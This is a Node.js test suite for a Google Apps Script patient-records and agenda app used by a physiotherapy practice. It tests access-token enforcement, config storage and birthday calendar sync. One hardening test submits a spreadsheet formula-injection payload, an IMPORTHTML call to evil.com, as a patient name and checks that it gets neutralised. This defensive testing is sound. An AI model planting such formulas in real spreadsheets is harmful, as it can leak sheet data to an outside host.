const { test, describe } = require('node:test');
const assert = require('node:assert/strict');

function validateScriptResponse(status, text) {
  if (status !== 200) throw new Error('HTTP ' + status);
  let data;
  try {
    data = JSON.parse(text);
  } catch (e) {
    throw new Error('Resposta inválida do servidor.');
  }
  if (!data || typeof data !== 'object') {
    throw new Error('Formato inesperado.');
  }
  if (data.handled === false) {
    throw new Error(data.error || 'Ação não reconhecida.');
  }
  if (data.success === false) {
    throw new Error(data.error || 'Erro no script.');
  }
  return data;
}

describe('postAction response validation', () => {
  test('accepts valid success JSON', () => {
    const res = validateScriptResponse(200, JSON.stringify({ success: true, handled: true }));
    assert.equal(res.success, true);
  });

  test('throws on HTML error pages from Google Apps Script', () => {
    assert.throws(() => {
      validateScriptResponse(200, '<!DOCTYPE html><html><body>Error</body></html>');
    }, /Resposta inválida/);
  });

  test('throws when handled is false', () => {
    assert.throws(() => {
      validateScriptResponse(200, JSON.stringify({ success: false, handled: false, error: 'Ação não reconhecida' }));
    }, /Ação não reconhecida/);
  });

  test('throws when success is false', () => {
    assert.throws(() => {
      validateScriptResponse(200, JSON.stringify({ success: false, handled: true, error: 'Falha ao gravar' }));
    }, /Falha ao gravar/);
  });
});

describe('Scarlet security & LGPD hardening', () => {
  const fs = require('node:fs');
  const path = require('node:path');
  const vm = require('node:vm');

  const codeGsSource = fs.readFileSync(path.join(__dirname, '..', 'Code.gs'), 'utf8');
  const htmlSource = fs.readFileSync(path.join(__dirname, '..', 'atendimentos.html'), 'utf8');

  function createScarletSandbox(configuredToken = '') {
    const props = new Map();
    if (configuredToken) props.set('ACCESS_TOKEN', configuredToken);
    const sheets = new Map();
    function makeSheet(name) {
      const rows = [];
      return {
        _name: name,
        _rows: rows,
        getName: () => name,
        getLastRow: () => rows.length,
        getMaxColumns: () => Math.max(30, rows[0] ? rows[0].length : 0),
        insertColumnsAfter: () => {},
        setFrozenRows: () => {},
        appendRow: (arr) => { rows.push(arr.slice()); },
        getDataRange: () => ({ getValues: () => (rows.length ? rows.map(r => r.slice()) : [['']]) }),
        getRange: (r, c, nr = 1, nc = 1) => ({
          getValues: () => {
            const out = [];
            for (let i = 0; i < nr; i++) {
              const row = rows[r - 1 + i] || [];
              const sl = [];
              for (let j = 0; j < nc; j++) sl.push(row[c - 1 + j]);
              out.push(sl);
            }
            return out;
          },
          setValue: (v) => {
            while (rows.length < r) rows.push([]);
            while (rows[r - 1].length < c) rows[r - 1].push('');
            rows[r - 1][c - 1] = v;
          },
          setValues: (vals) => {
            for (let i = 0; i < vals.length; i++) {
              const ri = r - 1 + i;
              while (rows.length <= ri) rows.push([]);
              for (let j = 0; j < vals[i].length; j++) {
                const ci = c - 1 + j;
                while (rows[ri].length <= ci) rows[ri].push('');
                rows[ri][ci] = vals[i][j];
              }
            }
          }
        })
      };
    }
    const ss = {
      getSheetByName: (n) => sheets.get(n) || null,
      insertSheet: (n) => { const s = makeSheet(n); sheets.set(n, s); return s; },
      deleteSheet: (sh) => { sheets.delete(sh.getName()); }
    };
    const sandbox = {
      console: { warn: () => {}, log: () => {}, error: () => {} },
      Logger: { log: () => {} },
      Utilities: { getUuid: () => '12345678-1234-1234-1234-1234567890ab' },
      PropertiesService: {
        getScriptProperties: () => ({
          getProperty: (k) => props.get(k) || null,
          setProperty: (k, v) => { props.set(k, v); },
          deleteProperty: (k) => { props.delete(k); }
        })
      },
      SpreadsheetApp: { getActiveSpreadsheet: () => ss },
      LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
      ContentService: {
        MimeType: { JSON: 'JSON', JAVASCRIPT: 'JS' },
        createTextOutput: (txt) => ({ getContent: () => txt, setMimeType() { return this; } })
      },
      Date, Math, JSON, String, Number, Boolean, Array, Object, RegExp, Error
    };
    vm.createContext(sandbox);
    vm.runInContext(codeGsSource, sandbox);
    return { sandbox, ss };
  }

  test('Code.gs nunca fica aberto: exige ACCESS_TOKEN configurado (fail-closed) e bloqueia formula injection', () => {
  const semToken = createScarletSandbox();
  const getSemConfig = JSON.parse(semToken.sandbox.doGet({ parameter: {} }).getContent());
  assert.equal(getSemConfig.success, false, 'sem ACCESS_TOKEN o GET deve ser negado');
  assert.equal(getSemConfig.authRequired, true);
  assert.equal(getSemConfig.tokenConfigured, false);
  const postSemConfig = JSON.parse(semToken.sandbox.doPost({
    postData: { contents: JSON.stringify({ action: 'create_patient', id: 'px', nome: 'Teste' }) }
  }).getContent());
  assert.equal(postSemConfig.success, false, 'sem ACCESS_TOKEN o POST deve ser negado');
  assert.equal(postSemConfig.authRequired, true);
  assert.equal(postSemConfig.tokenConfigured, false);
});

test('Code.gs exige ACCESS_TOKEN em doGet, JSONP e doPost quando ativado e bloqueia formula injection', () => {
    const { sandbox, ss } = createScarletSandbox('sc_segredo_teste_999');

    // GET sem token bloqueado
    const getNoTok = JSON.parse(sandbox.doGet({ parameter: {} }).getContent());
    assert.equal(getNoTok.success, false);
    assert.equal(getNoTok.authRequired, true);

    // JSONP sem token bloqueado com callback seguro
    const jsonpBad = sandbox.doGet({ parameter: { callback: 'cbMatrix', token: 'errado' } }).getContent();
    assert.ok(jsonpBad.startsWith('cbMatrix('));
    assert.ok(jsonpBad.includes('"authRequired":true'));

    // POST sem token bloqueado
    const postNoTok = JSON.parse(sandbox.doPost({
      postData: { contents: JSON.stringify({ action: 'create_patient', id: 'p1', nome: 'Teste' }) }
    }).getContent());
    assert.equal(postNoTok.success, false);
    assert.equal(postNoTok.authRequired, true);

    // POST com token valido funciona e neutraliza formula injection
    const postOk = JSON.parse(sandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'create_patient',
          token: 'sc_segredo_teste_999',
          id: 'p1',
          nome: '=IMPORTHTML("https://evil.com","table",1)',
          telefone: '+5516999990000'
        })
      }
    }).getContent());
    assert.equal(postOk.success, true);
    const pacRows = ss.getSheetByName('Pacientes')._rows;
    assert.equal(pacRows[1][1], "'=IMPORTHTML(\"https://evil.com\",\"table\",1)");
    assert.equal(pacRows[1][2], "'+5516999990000");

    // GET com token valido libera os dados
    const getOk = JSON.parse(sandbox.doGet({ parameter: { token: 'sc_segredo_teste_999' } }).getContent());
    assert.equal(getOk.success, true);
    assert.equal(getOk.tokenConfigured, true);
    assert.equal(getOk.pacientes.length, 1);
  });

  test('atendimentos.html possui CSP, suporte a token privado, LGPD e limpeza local', () => {
    assert.ok(htmlSource.includes('Content-Security-Policy'));
    assert.ok(htmlSource.includes('id="accessTokenInput"'));
    assert.ok(htmlSource.includes('function getAccessToken()'));
    assert.ok(htmlSource.includes('function openLgpdModal()'));
    assert.ok(htmlSource.includes('function logoutAndWipeLocalDevice()'));
  });

  test('Code.gs save_config persiste atalhos personalizados em Configuracoes e retorna no doGet', () => {
    const { sandbox, ss } = createScarletSandbox('sc_token_cfg_123');
    const customEstado = [{ id: 'e1', label: 'Dor lombar', text: 'Relata dor lombar moderada.' }];
    const customCondutas = [{ id: 'c1', label: '+ Ventosa', text: 'Ventosaterapia miofascial.' }];

    const resSave1 = JSON.parse(sandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'save_config',
          token: 'sc_token_cfg_123',
          config: {
            AtalhosEstadoClinico: JSON.stringify(customEstado),
            AtalhosCondutas: JSON.stringify(customCondutas)
          }
        })
      }
    }).getContent());
    assert.equal(resSave1.success, true);
    assert.deepEqual(Array.from(resSave1.savedKeys), ['AtalhosEstadoClinico', 'AtalhosCondutas']);
    const countAfterFirstSave = ss.getSheetByName('Configuracoes')._rows.length;

    // Atualiza chave existente sem duplicar linha
    const updatedEstado = [{ id: 'e2', label: 'Sem dor', text: 'Sem queixas.' }];
    const resSave2 = JSON.parse(sandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'save_config',
          token: 'sc_token_cfg_123',
          config: { AtalhosEstadoClinico: JSON.stringify(updatedEstado) }
        })
      }
    }).getContent());
    assert.equal(resSave2.success, true);

    const cfgRows = ss.getSheetByName('Configuracoes')._rows;
    assert.equal(cfgRows.length, countAfterFirstSave);
    assert.equal(cfgRows.filter((r) => r[0] === 'AtalhosEstadoClinico').length, 1);

    const getRes = JSON.parse(sandbox.doGet({ parameter: { token: 'sc_token_cfg_123' } }).getContent());
    assert.equal(getRes.success, true);
    assert.ok(Array.isArray(getRes.config));
    const foundEst = getRes.config.find((r) => r.Chave === 'AtalhosEstadoClinico');
    assert.ok(foundEst);
    assert.deepEqual(JSON.parse(foundEst.Valor), updatedEstado);
  });

  test('atendimentos.html possui script valido, containers de atalhos editaveis e hidrata config em array', () => {
    const scripts = [...htmlSource.matchAll(/<script(?![^>]*src=)[^>]*>([\s\S]*?)<\/script>/gi)].map((m) => m[1]);
    assert.ok(scripts.length > 0);
    for (const s of scripts) {
      new vm.Script(s);
    }

    for (const marker of [
      'id="newEvoEstadoChips"',
      'id="newEvoCondutasChips"',
      'id="editEvoEstadoChips"',
      'id="editEvoCondutasChips"',
      'function openQuickShortcutsManager(',
      'function hydrateQuickShortcutsFromConfig('
    ]) {
      assert.ok(htmlSource.includes(marker), 'Falta marcador: ' + marker);
    }

    const startIdx = htmlSource.indexOf('var DEFAULT_QUICK_ESTADO = [');
    const endIdx = htmlSource.indexOf('function applyQuickShortcutByIndex(');
    assert.ok(startIdx > -1 && endIdx > startIdx);
    const snippet = htmlSource.slice(startIdx, endIdx);

    const lsMap = new Map();
    const uiSandbox = {
      localStorage: {
        getItem: (k) => (lsMap.has(k) ? lsMap.get(k) : null),
        setItem: (k, v) => { lsMap.set(k, String(v)); }
      },
      Date, JSON, String, Number, Boolean, Array, Object
    };
    vm.createContext(uiSandbox);
    vm.runInContext(snippet, uiSandbox);

    assert.equal(uiSandbox.getQuickShortcuts('estado').length, 5);
    assert.equal(uiSandbox.getQuickShortcuts('condutas').length, 8);
    assert.equal(uiSandbox.getQuickShortcuts('observacoes').length, 0);

    const cloudArr = [
      { Chave: 'AtalhosEstadoClinico', Valor: JSON.stringify([{ id: 'x1', label: 'Cervicalgia', text: 'Dor cervical.' }]) },
      { Chave: 'AtalhosCondutas', Valor: JSON.stringify([{ id: 'y1', label: '+ TENS', text: 'TENS cervical.' }]) },
      { Chave: 'AtalhosObservacoes', Valor: JSON.stringify([{ id: 'o1', label: 'Sem queixas', text: 'Sem queixas após sessão.' }]) }
    ];
    uiSandbox.hydrateQuickShortcutsFromConfig(cloudArr);

    assert.equal(lsMap.get('ft_quick_estado_v1') !== undefined, true);
    assert.equal(lsMap.get('ft_quick_condutas_v1') !== undefined, true);
    assert.equal(lsMap.get('ft_quick_observacoes_v1') !== undefined, true);
    assert.equal(uiSandbox.getQuickShortcuts('estado')[0].label, 'Cervicalgia');
    assert.equal(uiSandbox.getQuickShortcuts('condutas')[0].label, '+ TENS');
    assert.equal(uiSandbox.getQuickShortcuts('observacoes')[0].label, 'Sem queixas');

    assert.ok(htmlSource.includes('id="newEvoObsChips"'));
    assert.ok(htmlSource.includes('id="editEvoObsChips"'));
    assert.ok(htmlSource.includes("DEFAULT_NEW_EVO_OBS = 'Sessão finalizada sem intercorrências'"));
    assert.ok(htmlSource.includes('if(!observacoes){'));
  });

  test('Code.gs cria, atualiza, remove e sincroniza eventos anuais de aniversário a partir de 2027 no Google Agenda', () => {
    const sheets = new Map();
    const createdSeries = [];
    const deletedSeriesIds = [];
    let evSeq = 1;

    function makeSheet(name) {
      const rows = [];
      return {
        _rows: rows,
        getName: () => name,
        getLastRow: () => rows.length,
        getMaxColumns: () => (rows[0] ? rows[0].length : 0),
        insertColumnsAfter: (after, cnt) => {
          for (const r of rows) while (r.length < after + cnt) r.push('');
        },
        setFrozenRows: () => {},
        appendRow: (arr) => { rows.push(arr.slice()); },
        deleteRow: (rowIndex1Based) => { rows.splice(rowIndex1Based - 1, 1); },
        getDataRange: () => ({
          getValues: () => rows.map((r) => r.slice())
        }),
        getRange: (r, c, nr, nc) => ({
          setFontWeight: () => {},
          getValues: () => {
            const out = [];
            for (let i = 0; i < (nr || 1); i++) {
              const row = rows[r - 1 + i] || [];
              const sl = [];
              for (let j = 0; j < (nc || 1); j++) sl.push(row[c - 1 + j]);
              out.push(sl);
            }
            return out;
          },
          setValue: (v) => {
            while (rows.length < r) rows.push([]);
            while (rows[r - 1].length < c) rows[r - 1].push('');
            rows[r - 1][c - 1] = v;
          },
          setValues: (vals) => {
            for (let i = 0; i < vals.length; i++) {
              const ri = r - 1 + i;
              while (rows.length <= ri) rows.push([]);
              for (let j = 0; j < vals[i].length; j++) {
                const ci = c - 1 + j;
                while (rows[ri].length <= ci) rows[ri].push('');
                rows[ri][ci] = vals[i][j];
              }
            }
          }
        })
      };
    }

    const calMock = {
      getId: () => 'scarletsantos7@gmail.com',
      getName: () => 'Scarlet Santos',
      createAllDayEventSeries: (title, startDate, recurrence, opts) => {
        const id = 'bday_ser_' + (evSeq++);
        const rec = { id, title, startDate, recurrence, opts };
        createdSeries.push(rec);
        return { getId: () => id };
      },
      getEventSeriesById: (id) => {
        const found = createdSeries.find((x) => x.id === id && !deletedSeriesIds.includes(id));
        if (!found) return null;
        return { deleteEventSeries: () => { deletedSeriesIds.push(id); } };
      },
      getEventById: () => null
    };

    const ss = {
      getSheetByName: (n) => sheets.get(n) || null,
      insertSheet: (n) => { const s = makeSheet(n); sheets.set(n, s); return s; },
      deleteSheet: (sh) => { sheets.delete(sh.getName()); },
      getSpreadsheetTimeZone: () => 'America/Sao_Paulo'
    };

    const calSandbox = {
      console: { warn: () => {}, log: () => {}, error: () => {} },
      Logger: { log: () => {} },
      Utilities: {
        getUuid: () => '12345678-1234-1234-1234-1234567890ab',
        formatDate: (d) => d.toISOString().slice(0, 10)
      },
      PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (k === 'ACCESS_TOKEN' ? 'sc_bday_token' : null) }) },
      SpreadsheetApp: { getActiveSpreadsheet: () => ss },
      Session: { getEffectiveUser: () => ({ getEmail: () => 'scarletsantos7@gmail.com' }) },
      CalendarApp: {
        getDefaultCalendar: () => calMock,
        getCalendarById: () => calMock,
        getAllCalendars: () => [calMock],
        newRecurrence: () => ({ addYearlyRule: () => ({ freq: 'YEARLY' }) })
      },
      LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
      ContentService: {
        MimeType: { JSON: 'JSON', JAVASCRIPT: 'JS' },
        createTextOutput: (txt) => ({ getContent: () => txt, setMimeType() { return this; } })
      },
      Date, Math, JSON, String, Number, Boolean, Array, Object, RegExp, Error
    };

    vm.createContext(calSandbox);
    vm.runInContext(codeGsSource, calSandbox);

    // 1. Novo paciente já com aniversário cria série a partir de 2027
    const resNew = JSON.parse(calSandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'create_patient',
          token: 'sc_bday_token',
          id: 'p_novo',
          nome: 'Ana Maria',
          nomeFantasia: 'Ana',
          dataNascimento: '1958-05-14'
        })
      }
    }).getContent());
    assert.equal(resNew.success, true);
    assert.equal(resNew.birthdayEventId, 'bday_ser_1');
    assert.equal(createdSeries[0].startDate.getFullYear(), 2027);
    assert.equal(createdSeries[0].startDate.getMonth(), 4);
    assert.equal(createdSeries[0].startDate.getDate(), 14);
    assert.ok(createdSeries[0].title.includes('Ana'));

    // 2. Paciente novo sem data -> insere data depois via update_patient
    calSandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'create_patient',
          token: 'sc_bday_token',
          id: 'p_sem_data',
          nome: 'Carlos Silva',
          dataNascimento: ''
        })
      }
    });
    assert.equal(createdSeries.length, 1);

    const resUpd = JSON.parse(calSandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'update_patient',
          token: 'sc_bday_token',
          id: 'p_sem_data',
          dataNascimento: '1970-11-20'
        })
      }
    }).getContent());
    assert.equal(resUpd.success, true);
    assert.equal(resUpd.birthdayEventId, 'bday_ser_2');
    assert.equal(createdSeries[1].startDate.getFullYear(), 2027);
    assert.equal(createdSeries[1].startDate.getMonth(), 10);
    assert.equal(createdSeries[1].startDate.getDate(), 20);

    // 3. Paciente preexistente na planilha (sem BirthdayEventId) é sincronizado por sync_birthdays; arquivado é ignorado
    const pacSheet = ss.getSheetByName('Pacientes');
    pacSheet.appendRow([
      'p_legado', 'Dona Lucia', '', '', '', '', '', '', '', '1945-03-08',
      '', '', '', '', '', '', '', '', 'Não', '', 'Lucia', '', '', '', '', '', '', '', ''
    ]);
    pacSheet.appendRow([
      'p_arch', 'Paciente Arquivado', '', '', '', '', '', '', '', '1950-07-01',
      '', '', '', '', '', '', '', '', 'Sim', '', '', '', '', '', '', '', '', '', ''
    ]);

    const resSync = JSON.parse(calSandbox.doPost({
      postData: { contents: JSON.stringify({ action: 'sync_birthdays', token: 'sc_bday_token' }) }
    }).getContent());
    assert.equal(resSync.success, true);
    assert.equal(resSync.syncedCount, 1);
    assert.equal(resSync.birthdayEventIds.p_legado, 'bday_ser_3');
    assert.equal(resSync.birthdayEventIds.p_arch, undefined);

    // 4. Arquivar remove o evento do calendário
    const resArch = JSON.parse(calSandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'update_patient',
          token: 'sc_bday_token',
          id: 'p_novo',
          arquivado: 'Sim'
        })
      }
    }).getContent());
    assert.equal(resArch.success, true);
    assert.equal(resArch.birthdayEventId, '');
    assert.ok(deletedSeriesIds.includes('bday_ser_1'));
  });

  test('atendimentos.html marca aniversários no calendário 2027+ e notifica na semana na aba Agenda', () => {
    for (const marker of [
      'id="agendaBirthdayTabBadge"',
      'id="agendaBirthdayBanner"',
      'function parseBirthMonthDay(',
      'function getPatientBirthdaysInMonth(',
      'function getPatientBirthdaysInWeek(',
      'function renderAgendaBirthdayNotification(',
      'function maybeAutoSyncBirthdays('
    ]) {
      assert.ok(htmlSource.includes(marker), 'Falta marcador: ' + marker);
    }

    const startIdx = htmlSource.indexOf('var MIN_BIRTHDAY_YEAR = 2027;');
    const endIdx = htmlSource.indexOf('function renderAgendaTab(){');
    assert.ok(startIdx > -1 && endIdx > startIdx);
    const snippet = htmlSource.slice(startIdx, endIdx);

    const bdaySandbox = {
      patients: [
        { id: 'p1', nome: 'Maria Clara', nomeFantasia: 'Dona Maria', dataNascimento: '1952-05-14', arquivado: 'Não', telefone: '16991234567' },
        { id: 'p2', nome: 'João Ano Novo', nomeFantasia: '', dataNascimento: '1980-01-01', arquivado: 'Não', telefone: '' },
        { id: 'p3', nome: 'Bissexto Teste', nomeFantasia: '', dataNascimento: '29/02/1992', arquivado: 'Não', telefone: '' },
        { id: 'p4', nome: 'Arquivado Teste', nomeFantasia: '', dataNascimento: '1970-05-14', arquivado: 'Sim', telefone: '' }
      ],
      pad: (n) => (n < 10 ? '0' + n : '' + n),
      isoDate: (d) => d.getFullYear() + '-' + (d.getMonth() + 1 < 10 ? '0' + (d.getMonth() + 1) : d.getMonth() + 1) + '-' + (d.getDate() < 10 ? '0' + d.getDate() : d.getDate()),
      onlyDigits: (s) => String(s || '').replace(/\D/g, ''),
      getPatientDisplayName: (p) => (p.nomeFantasia || p.nome),
      isInvalidPatientName: () => false,
      isBlockLabelName: () => false,
      Date, String, Number, Boolean, Array, Object, encodeURIComponent, RegExp
    };
    vm.createContext(bdaySandbox);
    vm.runInContext(snippet, bdaySandbox);

    // Somente 2027 em diante
    assert.equal(bdaySandbox.getBirthdayIsoForYear('1952-05-14', 2026), '');
    assert.equal(bdaySandbox.getBirthdayIsoForYear('1952-05-14', 2027), '2027-05-14');
    assert.equal(bdaySandbox.getBirthdayIsoForYear('29/02/1992', 2027), '2027-02-28');
    assert.equal(bdaySandbox.getBirthdayIsoForYear('29/02/1992', 2028), '2028-02-29');

    // Mapa mensal ignora 2026 e arquivados
    assert.deepEqual(Object.keys(bdaySandbox.getPatientBirthdaysInMonth(2026, 4)), []);
    const may2027 = bdaySandbox.getPatientBirthdaysInMonth(2027, 4);
    assert.equal((may2027['2027-05-14'] || []).length, 1);
    assert.equal(may2027['2027-05-14'][0].id, 'p1');

    // Notificação na semana do aniversário
    const weekMay = bdaySandbox.getPatientBirthdaysInWeek('2027-05-11');
    assert.equal(weekMay.length, 1);
    assert.equal(weekMay[0].dateIso, '2027-05-14');
    assert.equal(weekMay[0].ageLabel, '75 anos');

    // Semana da virada 2026 -> 2027 inclui 01/01/2027 sem incluir datas de 2026
    const weekNewYear = bdaySandbox.getPatientBirthdaysInWeek('2026-12-30');
    assert.equal(weekNewYear.length, 1);
    assert.equal(weekNewYear[0].dateIso, '2027-01-01');
  });

  test('notificação fica abaixo de mês/ano, pode ser fechada e reaberta individualmente ao lado de Exibir valores', () => {
    const idxMonthNav = htmlSource.indexOf('<div class="month-nav">');
    const idxBanner = htmlSource.indexOf('<div id="agendaBirthdayBanner">');
    assert.ok(idxMonthNav > -1 && idxBanner > idxMonthNav, 'agendaBirthdayBanner deve ficar abaixo de month-nav');

    const idxShowBtn = htmlSource.indexOf('id="agendaShowNotifsBtn"');
    const idxEyeBtn = htmlSource.indexOf('id="agendaEyeToggleBtn"');
    assert.ok(idxShowBtn > -1 && idxShowBtn < idxEyeBtn);
    assert.ok(htmlSource.includes('Exibir notificações'));

    const startIdx = htmlSource.indexOf('var MIN_BIRTHDAY_YEAR = 2027;');
    const endIdx = htmlSource.indexOf('function renderAgendaTab(){');
    const snippet = htmlSource.slice(startIdx, endIdx);

    const ls = new Map();
    const showBtnClasses = new Set(['eye-toggle-btn', 'hidden']);
    const notifSandbox = {
      patients: [{ id: 'p1', nome: 'Maria', dataNascimento: '1960-03-17', arquivado: 'Não' }],
      agendaMonth: new Date(2027, 2, 1),
      agendaSelectedDay: null,
      localStorage: {
        getItem: (k) => (ls.has(k) ? ls.get(k) : null),
        setItem: (k, v) => { ls.set(k, String(v)); }
      },
      document: {
        getElementById: (id) => {
          if (id === 'agendaShowNotifsBtn') return { classList: { add: (c) => showBtnClasses.add(c), remove: (c) => showBtnClasses.delete(c) }, title: '' };
          if (id === 'agendaBirthdayBanner') return { innerHTML: '' };
          return null;
        }
      },
      pad: (n) => (n < 10 ? '0' + n : '' + n),
      isoDate: (d) => d.getFullYear() + '-' + (d.getMonth() + 1 < 10 ? '0' + (d.getMonth() + 1) : d.getMonth() + 1) + '-' + (d.getDate() < 10 ? '0' + d.getDate() : d.getDate()),
      formatDateBR: (s) => s.split('-').reverse().join('/'),
      monthLabelCap: () => 'Março De 2027',
      onlyDigits: (s) => String(s || '').replace(/\D/g, ''),
      getPatientDisplayName: (p) => p.nome,
      isInvalidPatientName: () => false,
      isBlockLabelName: () => false,
      escapeHtml: (s) => String(s || ''),
      escapeJsAttr: (s) => String(s || '').replace(/\\/g, '\\\\').replace(/'/g, "\\'"),
      Date, String, Number, Boolean, Array, Object, JSON, encodeURIComponent, RegExp
    };
    vm.createContext(notifSandbox);
    vm.runInContext(snippet, notifSandbox);

    notifSandbox.renderAgendaBirthdayNotification();
    assert.equal(showBtnClasses.has('hidden'), true);

    notifSandbox.dismissBirthdayNotification('month:2027-03');
    notifSandbox.dismissBirthdayNotification('week:2027-05-09');
    assert.equal(showBtnClasses.has('hidden'), false);
    assert.equal(Object.keys(notifSandbox.getDismissedBirthdayNotifs()).length, 2);

    // Reabre apenas a notificação desejada
    notifSandbox.restoreBirthdayNotification('month:2027-03');
    const remaining = notifSandbox.getDismissedBirthdayNotifs();
    assert.equal(remaining['month:2027-03'], undefined);
    assert.ok(remaining['week:2027-05-09']);
    assert.equal(showBtnClasses.has('hidden'), false);
  });
});
